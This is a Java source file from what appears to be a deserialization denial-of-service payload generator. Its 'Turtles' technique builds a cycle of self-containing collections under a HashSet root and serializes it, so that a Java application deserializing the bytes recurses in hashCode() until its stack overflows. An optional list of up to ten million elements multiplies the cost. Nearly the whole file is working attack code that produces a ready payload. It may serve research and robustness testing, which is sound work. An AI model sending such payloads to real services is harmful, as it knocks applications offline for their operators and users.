package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.List;
import java.util.Map;

/**
 * Turtles all the way down (Dietrich et al., ECOOP 2017) for java.io.ObjectInputStream.
 *
 * The graph is a cycle of `depth` collections: each contains the next, and the last contains
 * the first, so with depth=1 a single collection contains itself. The root is a hash-based
 * collection whose readObject hashes the first collection of the cycle (the trampoline). The
 * hashCode() of the collections is computed from their elements without a guard against
 * cycles (a child-recursive method), so hashing the cycle recurses until the stack overflows.
 *
 * The cycle lies below the root, not through it: ObjectInputStream assigns a handle to an
 * object before it reads its contents, so the back-reference that closes the cycle can point
 * to a collection that is still being read. Every collection of the cycle hashes its elements
 * while it is still incomplete, which ends, and the root hashes the first collection once the
 * cycle is complete.
 *
 * With count > 0, the first collection of the cycle also holds, before the next one, an
 * ArrayList of `count` elements (one Integer, referred to `count` times). Every level of the
 * recursion hashes that list before it recurses, so the cost of hashing the list is multiplied
 * by the number of levels that the stack allows (an amplifier). With node=hashset or
 * linkedhashset, the order of the elements decides whether the list is hashed first.
 */
final class Turtles implements Technique {
    @Override
    public String id() {
        return "java/jdk/turtles";
    }

    @Override
    public String summary() {
        return "A collection that contains itself, whose hashCode() recurses until the stack overflows (stack)";
    }

    @Override
    public String doc() {
        return "docs/techniques/turtles/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("depth", 1, 1, 100,
                        "Number of collections in the cycle; 1 is a collection that contains itself"),
                Param.integer("count", 0, 0, 10000000,
                        "Elements of a list that the first collection of the cycle holds before the next one;"
                                + " every level of the recursion hashes it again"),
                Param.choice("node", "arraylist", SerialDos.NODES, "Collection class of the cycle"),
                Param.choice("trampoline", "hashset", SerialDos.TRAMPOLINES,
                        "Hash-based collection at the root whose readObject hashes the first collection of the cycle"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        int depth = ((Long) params.get("depth")).intValue();
        String node = (String) params.get("node");
        String trampoline = (String) params.get("trampoline");
        int count = ((Long) params.get("count")).intValue();

        List<Collection> cycle = new ArrayList<Collection>(depth);
        for (int i = 0; i < depth; i++) cycle.add(SerialDos.newNode(node));
        // The root receives the first collection while it is empty, and each collection receives
        // the next one while that is empty. Closing the cycle last hashes the chain once with a
        // hash-based node, which ends, because the cycle isn't closed yet.
        Object root = SerialDos.newTrampoline(trampoline);
        SerialDos.add(root, cycle.get(0));
        if (count > 0) {
            List<Object> heavy = new ArrayList<Object>(count);
            Integer element = Integer.valueOf(1);
            for (int i = 0; i < count; i++) heavy.add(element);
            cycle.get(0).add(heavy);
        }
        for (int i = 0; i + 1 < depth; i++) cycle.get(i).add(cycle.get(i + 1));
        cycle.get(depth - 1).add(cycle.get(0));

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        ObjectOutputStream out = new ObjectOutputStream(bytes);
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }
}
